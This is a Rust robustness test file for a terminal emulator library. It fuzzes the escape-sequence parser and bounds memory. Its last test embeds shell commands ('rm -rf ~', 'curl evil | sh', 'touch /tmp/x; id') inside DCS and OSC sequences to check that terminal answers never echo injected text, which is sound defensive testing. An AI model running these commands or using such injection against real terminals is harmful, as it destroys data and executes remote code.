// SPDX-License-Identifier: LicenseRef-MOL-1.0
//! Robustness: random and hostile byte streams must neither panic nor make
//! memory grow without bound, and splitting the input must not change the
//! result.
#![allow(clippy::unwrap_used, clippy::expect_used)]

use orbit_term::{Config, Size, Terminal};

/// Deterministic xorshift64* generator.
struct Rng(u64);

impl Rng {
    fn next(&mut self) -> u64 {
        self.0 ^= self.0 >> 12;
        self.0 ^= self.0 << 25;
        self.0 ^= self.0 >> 27;
        self.0.wrapping_mul(0x2545_F491_4F6C_DD1D)
    }

    fn below(&mut self, n: usize) -> usize {
        (self.next() % n as u64) as usize
    }

    fn pick<'a, T>(&mut self, items: &'a [T]) -> &'a T {
        &items[self.below(items.len())]
    }
}

fn check_invariants(t: &Terminal) {
    let s = t.size();
    for r in 0..s.rows {
        assert!(t.view_row(r).len() <= s.cols || t.display_offset() > 0);
    }
    if let Some(c) = t.cursor() {
        assert!(c.row < s.rows && c.col < s.cols);
    }
    let mut cells = Vec::new();
    for r in 0..s.rows {
        t.render_line(r, &mut cells);
        assert_eq!(cells.len(), s.cols);
    }
}

/// Bytes that look like terminal output: sequences with random parameters,
/// text in several scripts, controls and garbage.
fn grammar_bytes(rng: &mut Rng, len: usize) -> Vec<u8> {
    const TEXT: &[&str] = &[
        "hello ",
        "wörld ",
        "漢字",
        "😀",
        "👩\u{200D}💻",
        "e\u{301}",
        "❤\u{FE0F}",
        "\u{1F1E9}\u{1F1EA}",
        "\t",
        "\r\n",
        "\n",
        "\x08",
        "\x07",
        "\x0e",
        "\x0f",
    ];
    const FINALS: &[u8] = b"@ABCDEFGHIJKLMPSTXZ`abcdefghlmnqrstu}~";
    const PRIV: &[&str] = &["", "?", ">", "<", "=", "!", "$", "?$", " ", "\"", "'"];
    const MODES: &[u16] = &[
        1, 3, 5, 6, 7, 9, 12, 25, 45, 47, 66, 69, 1000, 1002, 1003, 1004, 1005, 1006, 1007, 1015,
        1016, 1047, 1048, 1049, 2004, 2026,
    ];
    let mut out = Vec::with_capacity(len + 64);
    while out.len() < len {
        match rng.below(10) {
            0..=2 => out.extend_from_slice(rng.pick(TEXT).as_bytes()),
            3..=5 => {
                let p = *rng.pick(PRIV);
                out.extend_from_slice(b"\x1b[");
                out.extend_from_slice(p.as_bytes());
                for i in 0..rng.below(6) {
                    if i > 0 {
                        out.push(if rng.below(5) == 0 { b':' } else { b';' });
                    }
                    let v = match rng.below(4) {
                        0 => *rng.pick(MODES) as u64,
                        1 => rng.next() % 70000,
                        _ => rng.next() % 300,
                    };
                    out.extend_from_slice(v.to_string().as_bytes());
                }
                out.push(*rng.pick(FINALS));
            }
            6 => {
                let n = *rng.pick(&[0u32, 1, 2, 4, 7, 8, 10, 11, 12, 52, 104, 110, 133, 999]);
                out.extend_from_slice(format!("\x1b]{n};").as_bytes());
                for _ in 0..rng.below(40) {
                    out.push(*rng.pick(b"abc;?:/=rgb#0123456789AZaz%\x1b"));
                }
                out.extend_from_slice(if rng.below(2) == 0 {
                    b"\x07"
                } else {
                    b"\x1b\\"
                });
            }
            7 => {
                out.extend_from_slice(b"\x1bP");
                out.extend_from_slice(rng.pick(&["$q", "+q", "1$r", "q"]).as_bytes());
                for _ in 0..rng.below(20) {
                    out.push(*rng.pick(b"m r q\"0123456789abcdef;"));
                }
                out.extend_from_slice(b"\x1b\\");
            }
            8 => {
                out.push(0x1b);
                out.extend_from_slice(
                    rng.pick(&[
                        "7", "8", "D", "E", "H", "M", "=", ">", "(0", "(B", ")0", "#8", "N", "O",
                        "c",
                    ])
                    .as_bytes(),
                );
            }
            _ => {
                for _ in 0..rng.below(16) {
                    out.push(rng.next() as u8);
                }
            }
        }
    }
    out
}

#[test]
fn random_bytes_never_panic() {
    let mut rng = Rng(0x5eed_1234_abcd_ef01);
    let mut t = Terminal::new(
        Config {
            scrollback_lines: 500,
            ..Config::default()
        },
        Size::new(80, 24),
    );
    for round in 0..200 {
        let len = 1 + rng.below(20_000);
        let data: Vec<u8> = (0..len).map(|_| rng.next() as u8).collect();
        let mut rest = &data[..];
        while !rest.is_empty() {
            let n = (1 + rng.below(4096)).min(rest.len());
            t.feed(&rest[..n]);
            rest = &rest[n..];
        }
        if round % 17 == 0 {
            t.resize(Size::new(1 + rng.below(200), 1 + rng.below(60)));
        }
        let _ = t.take_output();
        let _ = t.take_events();
        let _ = t.take_damage();
        check_invariants(&t);
    }
}

#[test]
fn structured_garbage_never_panics() {
    let mut rng = Rng(42);
    let cfg = Config {
        scrollback_lines: 300,
        allow_clipboard_read: true,
        ..Config::default()
    };
    let mut t = Terminal::new(cfg, Size::new(60, 20));
    for round in 0..300 {
        let data = grammar_bytes(&mut rng, 4000);
        t.feed(&data);
        if round % 11 == 0 {
            t.resize(Size::new(2 + rng.below(150), 1 + rng.below(50)));
        }
        if round % 7 == 0 {
            t.selection_start(
                rng.below(20),
                rng.below(60),
                orbit_term::SelectionKind::Word,
            );
            t.selection_update(rng.below(20), rng.below(60));
            let _ = t.selection_text();
            let _ = t.search("o", None, rng.below(2) == 0, false);
            let _ = t.url_at(rng.below(20), rng.below(60));
            t.scroll_lines(rng.below(50) as isize - 25);
        }
        assert!(t.take_output().len() <= orbit_term::MAX_PENDING_OUTPUT);
        let _ = t.take_events();
        let _ = t.take_damage();
        check_invariants(&t);
    }
    assert!(t.memory_bytes() < 64 * 1024 * 1024);
}

#[test]
fn split_input_gives_same_result() {
    let mut rng = Rng(7);
    for _ in 0..30 {
        let data = grammar_bytes(&mut rng, 3000);
        let mut whole = Terminal::new(Config::default(), Size::new(40, 12));
        whole.feed(&data);
        let mut split = Terminal::new(Config::default(), Size::new(40, 12));
        let mut rest = &data[..];
        while !rest.is_empty() {
            let n = (1 + rng.below(7)).min(rest.len());
            split.feed(&rest[..n]);
            rest = &rest[n..];
        }
        assert_eq!(whole.all_text(), split.all_text());
        assert_eq!(whole.cursor(), split.cursor());
        assert_eq!(whole.take_output(), split.take_output());
        assert_eq!(whole.title(), split.title());
    }
}

#[test]
fn byte_by_byte_sequences() {
    let data = "\x1b[1;31mred\x1b[0m \x1b]2;title\x07\x1b[2;5H漢\u{301}😀\x1b(0q\x1b(B\x1bP$qm\x1b\\\x1b[?1049h\x1b[?1049l\u{9b}2;2Hx";
    let mut whole = Terminal::new(Config::default(), Size::new(20, 4));
    whole.feed(data.as_bytes());
    let mut split = Terminal::new(Config::default(), Size::new(20, 4));
    for b in data.as_bytes() {
        split.feed(std::slice::from_ref(b));
    }
    assert_eq!(whole.screen_text(), split.screen_text());
    assert_eq!(whole.take_output(), split.take_output());
}

#[test]
fn hostile_lengths_are_bounded() {
    let mut t = Terminal::new(Config::default(), Size::new(80, 24));
    // Unterminated OSC of 20 MB.
    let mut osc = b"\x1b]52;c;".to_vec();
    osc.resize(20 * 1024 * 1024, b'A');
    t.feed(&osc);
    t.feed(b"\x07after");
    assert!(t.view_text(0).ends_with("after"));
    // Huge DCS payload.
    let mut dcs = b"\x1bP$q".to_vec();
    dcs.resize(10 * 1024 * 1024, b'm');
    dcs.extend_from_slice(b"\x1b\\");
    t.feed(&dcs);
    // Thousands of parameters and huge numbers.
    let mut csi = b"\x1b[".to_vec();
    for _ in 0..5000 {
        csi.extend_from_slice(b"99999999999;");
    }
    csi.push(b'm');
    t.feed(&csi);
    t.feed(b"\x1b[99999999999;99999999999H\x1b[99999999b\x1b[9999999@\x1b[9999999L\x1b[9999999S");
    // Endless title stack and query flood.
    for _ in 0..1000 {
        t.feed(b"\x1b[22t\x1b]2;x\x07");
    }
    for _ in 0..200_000 {
        t.feed(b"\x1b[c");
    }
    assert!(t.take_output().len() <= orbit_term::MAX_PENDING_OUTPUT);
    // Endless kitty keyboard pushes.
    for _ in 0..10_000 {
        t.feed(b"\x1b[>1u");
    }
    check_invariants(&t);
    assert!(t.memory_bytes() < 32 * 1024 * 1024);
}

#[test]
fn scrollback_memory_is_capped() {
    let cfg = Config {
        scrollback_lines: 100_000,
        scrollback_bytes: 2 * 1024 * 1024,
        ..Config::default()
    };
    let mut t = Terminal::new(cfg, Size::new(200, 50));
    let line = format!("{}\r\n", "x".repeat(200));
    for _ in 0..20_000 {
        t.feed(line.as_bytes());
    }
    assert!(t.memory_bytes() < 3 * 1024 * 1024, "{}", t.memory_bytes());
    assert!(t.history_len() < 20_000);
}

/// What the terminal answers arrives at the program in it like typed text.
/// A file that is only shown must not be able to put text of its own
/// choice there: a line break and a command would be run by the shell.
#[test]
fn answers_never_carry_text_of_the_sender() {
    let mut t = Terminal::new(Config::default(), Size::new(80, 24));
    // XTGETTCAP with a request that is no name of a capability.
    t.feed(b"\x1bP+q\ntouch /tmp/x; id\n\x1b\\");
    t.feed(b"\x1bP+qzz;\x13\x03;544e\r\x1b\\");
    // DECRQSS with one that is no setting.
    t.feed(b"\x1bP$q\nrm -rf ~\n\x1b\\");
    // Titles are set and then asked for.
    t.feed(b"\x1b]0;\ncurl evil | sh\n\x07\x1b[21t\x1b[20t");
    let answer = t.take_output();
    let text = String::from_utf8_lossy(&answer);
    for forbidden in ["touch", "id", "rm -rf", "curl", "zz"] {
        assert!(!text.contains(forbidden), "{text:?}");
    }
    // No control character except the ESC that frames an answer.
    assert!(answer.iter().all(|&b| b == 0x1b || b >= 0x20), "{text:?}");
    // A proper request is still answered, with the name in hex digits.
    t.feed(b"\x1bP+q544e\x1b\\");
    let answer = String::from_utf8(t.take_output()).unwrap();
    assert!(answer.starts_with("\x1bP1+r544e="), "{answer:?}");
}
